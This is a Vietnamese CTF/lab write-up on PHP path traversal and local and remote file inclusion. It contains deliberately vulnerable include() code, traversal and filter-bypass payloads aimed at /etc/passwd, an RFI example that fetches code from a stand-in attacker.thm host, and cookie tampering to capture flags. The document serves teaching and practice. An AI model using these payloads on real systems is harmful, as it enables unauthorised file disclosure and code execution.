# File inclusion

Lab thiên hướng pentest các web chạy PHP

## Task 3

cách ứng dụng web dùng tham số URL để chọn tệp và vì sao cơ chế đó có thể dẫn đến Path Traversal hoặc File Inclusion. Ví dụ, với `get.php?file=userCV.pdf`, ứng dụng lấy `userCV.pdf` từ tham số file để tìm bản CV cần trả về. Lỗ hổng xuất hiện khi ứng dụng cho phép giá trị đó quyết định đường dẫn mà không kiểm tra tệp có nằm trong thư mục được phép hay không.

### `file_get_contents()` làm gì?

Trong PHP, `file_get_contents($path)` đọc nội dung tệp và trả về dưới dạng chuỗi. Nếu đọc thất bại, hàm trả về false. Trong ví dụ dưới đây, echo mới là phần gửi nội dung đã đọc về cho người dùng qua phản hồi HTTP.

```php
$file = $_GET['file'];
echo file_get_contents('/var/www/app/CVs/' . $file);
```

- Với `file=userCV.pdf`, PHP đọc `/var/www/app/CVs/userCV.pdf`.
- Với `file=../../../../etc/passwd`, mỗi `../` đi lên một thư mục. Đường dẫn thoát khỏi thư mục CVs và trỏ tới `/etc/passwd`. Nếu tiến trình PHP có quyền đọc tệp đó, echo sẽ trả nội dung về cho người gửi yêu cầu.

### Path Traversal và File Inclusion khác nhau thế nào?

| Cơ chế                                   | Điều xảy ra trong ví dụ                                                                                                                                                         |
| ---------------------------------------- | ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| Path Traversal với `file_get_contents()` | Người dùng điều khiển đường dẫn để đọc tệp ngoài thư mục dự kiến. Nếu tệp chứa mã PHP, hàm đọc mã đó dưới dạng dữ liệu.                                                         |
| File Inclusion với `include()`           | PHP nạp tệp được chỉ định và thực thi các đoạn mã nằm trong thẻ PHP. Tệp trên máy chủ là trường hợp LFI. Tệp từ máy chủ bên ngoài là trường hợp RFI, nếu cấu hình PHP cho phép. |

Trong ví dụ đọc CV, rủi ro trực tiếp là lộ nội dung tệp mà tiến trình PHP có quyền đọc. Trong ví dụ dùng `include()`, nếu người dùng điều khiển được cả tệp được nạp và mã PHP bên trong, lỗ hổng có thể dẫn đến thực thi mã trên máy chủ.

## Task 4

Local File Inclusion (LFI) xảy ra khi người dùng có thể khiến ứng dụng nạp một tệp cục bộ ngoài dự kiến. Trong đoạn này, tham số lang vốn dùng để chọn tệp ngôn ngữ như `EN.php` hoặc `AR.php`, nhưng ứng dụng đưa giá trị đó thẳng vào `include()` mà không kiểm tra.

### Hai tình huống trong lab

| Tình huống                       | Code PHP                                | Cách hoạt động                                                                                                                    |
| -------------------------------- | --------------------------------------- | --------------------------------------------------------------------------------------------------------------------------------- |
| Lab 1 — Không có thư mục cố định | `include($_GET['lang'])`                | Gửi `?lang=/etc/passwd`. Vì đầu vào được dùng trực tiếp, PHP có thể nạp tệp theo đường dẫn tuyệt đối nếu tiến trình có quyền đọc. |
| Lab 2 — Có tiền tố `languages/`  | `include('languages/' . $_GET['lang'])` | Gửi `?lang=../../../../etc/passwd`. Mỗi `../` lùi một cấp thư mục, nên đường dẫn cuối cùng có thể trỏ ra ngoài `languages/`.      |

Trong Lab 2, có thể thử `?lang=THM` trước. Nếu ứng dụng hiển thị lỗi PHP, thông báo có thể chứa `languages/THM`, qua đó cho biết tiền tố mà máy chủ ghép vào đầu vào.

### `include()` khác `file_get_contents()` thế nào?

- `file_get_contents()` đọc tệp và trả nội dung dưới dạng chuỗi. Ở ví dụ trước, echo gửi chuỗi đó về trình duyệt.
- `include()` nạp tệp và thực thi phần nằm trong thẻ PHP. Nội dung ngoài thẻ PHP được đưa ra đầu ra. Vì vậy, nạp `/etc/passwd` thường chỉ làm lộ văn bản, còn nạp một tệp cục bộ chứa mã PHP do người tấn công kiểm soát có thể dẫn tới thực thi mã trên máy chủ.

Ở Lab 2, chuỗi `../` là Path Traversal dùng để thoát khỏi thư mục `languages/`. Việc `include()` nạp tệp cục bộ mà người dùng chọn là LFI. Hai cơ chế này xuất hiện trong cùng một yêu cầu.

## Task 5

Tận dụng hướng dẫn kiểm thử Local File Inclusion (LFI) theo kiểu black-box, tức là kiểm thử khi không có mã nguồn. Trong các lab, việc thay đổi tham số lang rồi đọc lỗi từ `include()` để suy ra máy chủ đã thêm, xóa hoặc kiểm tra phần nào của đường dẫn.

| Lab                                    | Dấu hiệu và cơ chế                                                                                                                                                                                                                                                                                                                                               |
| -------------------------------------- | ---------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| 3 — Tự thêm đuôi `.php`                | Gửi `?lang=THM` và thấy lỗi `include(languages/THM.php)`. Lỗi cho biết ứng dụng ghép `languages/` vào đầu và `.php` vào cuối. Vì vậy, kể cả khi chuỗi `../` đưa đường dẫn lên đến /, PHP vẫn tìm `/etc/passwd.php`. Trên PHP cũ, `%00` có thể làm đường dẫn bị cắt ngay sau passwd. PHP bắt đầu từ chối đường dẫn chứa ký tự null từ bản 5.3.4. php.net          |
| 4 — Chặn theo chuỗi chính xác          | Nếu bộ lọc chỉ chặn chuỗi đúng bằng `/etc/passwd`, việc thêm ký tự có thể vượt qua phép so sánh. Đường dẫn sau đó còn phải mở được tệp. Cụ thể, nếu Linux nhận trực tiếp `/etc/passwd/.` hoặc `/etc/passwd/..`, nó trả `ENOTDIR` vì passwd là tệp thường. Kết quả trong lab phụ thuộc vào cách ứng dụng hoặc PHP xử lý đường dẫn trước khi mở. Linux manual page |
| 5 — Xóa `../` một lượt                 | Nếu nhập nhiều `../` mà lỗi chỉ còn `include(languages/etc/passwd)`, ứng dụng có thể đang xóa chuỗi này. Với đầu vào `....//`, khi bộ lọc xóa `../` nằm ở giữa, phần còn lại ghép thành một `../` mới. Cách này hoạt động nếu bộ lọc chỉ thay thế một lượt.                                                                                                      |
| 6 — Bắt buộc bắt đầu bằng `languages/` | Đầu vào dạng `languages/../../../../../etc/os-release` vượt qua phép kiểm tra tiền tố vì vẫn bắt đầu bằng `languages/`. Khi đường dẫn được phân giải, các đoạn `../` có thể đưa nó ra ngoài thư mục đó.                                                                                                                                                          |

Một chỗ dễ đếm nhầm ở Lab 3 là phải tính từ thư mục mà đường dẫn thực sự bắt đầu. Nếu `languages/` nằm ngay dưới `/var/www/html/THM-4/`, thì từ `/var/www/html/THM-4/languages/` cần 5 lần `../` để lên /. Đoạn mô tả ghi 4 lần trong URL nhưng lại hiện 5 lần trong thông báo lỗi.

Trong black-box, thông báo lỗi cho biết `include()` đã thử mở đường dẫn nào. Khi phản hồi thực sự chứa nội dung của một tệp cục bộ ngoài phạm vi dự kiến, bạn mới xác nhận được LFI trong các lab này.

Với câu thứ nhât lab#3 thì tận dụng kĩ thuật Keyword Filtering with Path Bypass

Câu hỏi thứ 2 đọc thẳng file `lab4.php` xem hàm file_get_contents

Câu hỏi thứ 3 vào `lab6` nhập examble thấy file có quyền đọc các file trong thư mục `THM-profile`

Câu hỏi thứ 4 vì file chỉ chấp nhận có đường dẫn `THM-profile` nên sẽ đi từ path này đến path `/etc/os-release` bằng `THM-profile/../../../../etc/os-release` và từ đó đọc được file

## Task 6

Remote File Inclusion (RFI) xảy ra khi ứng dụng đưa URL do người dùng kiểm soát vào `include()` hoặc `require()`. Với LFI, tệp được nạp nằm trên máy chủ đích. Với RFI, tệp nằm trên máy chủ bên ngoài, nên người tấn công có thể tự chuẩn bị nội dung và để ứng dụng đích tải về. Manual

### Luồng trong lab

1. Máy pentest phục vụ tệp `cmd.txt` tại `http://attacker.thm/cmd.txt`. Tệp chứa `<?php echo "Hello THM"; ?>` và được trả về dưới dạng văn bản.
2. Máy pentest gửi yêu cầu `http://webapp.thm/index.php?lang=http://attacker.thm/cmd.txt`.
3. Máy web đích đưa giá trị lang vào `include()`, rồi chính máy web gửi HTTP GET đến attacker.thm để lấy nội dung tệp.
4. PHP trên máy web đích thực thi phần mã nằm trong thẻ `<?php ... ?>`, nên phản hồi hiển thị Hello THM. Đuôi `.txt` vẫn dùng được vì `include()` xử lý nội dung nhận được. Nếu nội dung đó là mã do người tấn công kiểm soát, RFI có thể dẫn đến thực thi mã từ xa (RCE) với quyền của tiến trình PHP. Manual

### Điểm cần sửa trong mô tả về cấu hình PHP

- `allow_url_fopen` mặc định bật. Nó cho phép các hàm đọc tệp như `file_get_contents()` đọc nội dung từ URL.
- `allow_url_include` mặc định tắt. Đây là tùy chọn cấp phép cho `include()` và `require()` nạp qua URL, và nó yêu cầu `allow_url_fopen` cũng bật. Với ví dụ RFI qua HTTP trong lab, cả hai tùy chọn đều phải bật.

## Task 7

### Flag 1

trong trang có gi rõ đổi sang phương thức post, thử request tìm luôn `/etc/flag2` thì trang đang dùng phương thức GET nên trên Burpsuite chuyển tiếp sang repeater đổi lại request sang POST và send lại data nhận response

```html
       <div class='mt-5 mb-5'>
          <h5>Current Path</h5>
          <div class='file-Location'><code>/var/www/html</code></div>
        </div>
        <div>
          <h5>File Content Preview of <b>/etc/flag1</b></h5>
	  <code>F1x3d-iNpu7-f0rrn
</code>
    </div>
```

Biết thư mục hiện tại là `/var/wwww/html/`
file flag1 có nội dung là `F1x3d-iNpu7-f0rrn`

### Flag 2

Khi vào đang đăng nhập với quyền người dùng Guest nên không có quyền, vào cookie chuyển đổi quyền thành admins reload lại trang và đang thấy file đang mở file `admins.php` tức là trang hiện tại sẽ mở file theo value cookie kèm đuôi php vậy nên cần truyền vào value là đường dẫn file cần tìm và loại bỏ đuôi php đi, nhập `/etc/flag2%00` thì nó xuất hiện `includes//etc/flag2` tức là nó mặc định nối đên `/include`  nên phải điểu chỉnh lại để di chuyển đến `/etc` mà thư mục hiện tại đang là `/var/www/html` nên nó sẽ truy cập thêm là `/var/www/html` nên cần phải truyên vào `../../../../` để ra được thư mục etc nên nhập `../../../../etc/flag2%00` thì lúc này đã đọc được file và lấy được flag

### Flag 3

Nhập thử `/etc/flag3` thì nhận được `etcflag.php` tức nó đang tự động loại kĩ tự / cũng như các sô và nó luôn kèm luôn `.php` vào đằng sau => cần tìm cách thêm được / và số 3 và loại bỏ đuôi `.php` đi
Hương đầu loại bỏ đuôi php thì thêm `%00`  nhưng logic code cũng loại bỏ % là kí tự đặc biệt kí tự số nên nó đã bị loại điều cần là phải vượt qua cơ chế loại bỏ kí tự đặc biệt và kí tự số, thử cả mã hóa url vẫn không khả dụng
Thử tiếp cách đổi phương thức truy vẫn giống như flag1, chuyển tiếp vào Burpsuite và thu được kết quả đúng như mong đợi

```html
       <div class='mt-5 mb-5'>
          <h5>Current Path</h5>
          <div class='file-Location'><code>/var/www/html</code></div>
        </div>
        <div>
          <h5>File Content Preview of <b>../../../../etc/flag3
          </b></h5>
	  <code>P0st_1s_w0rk1in9
</code>
```
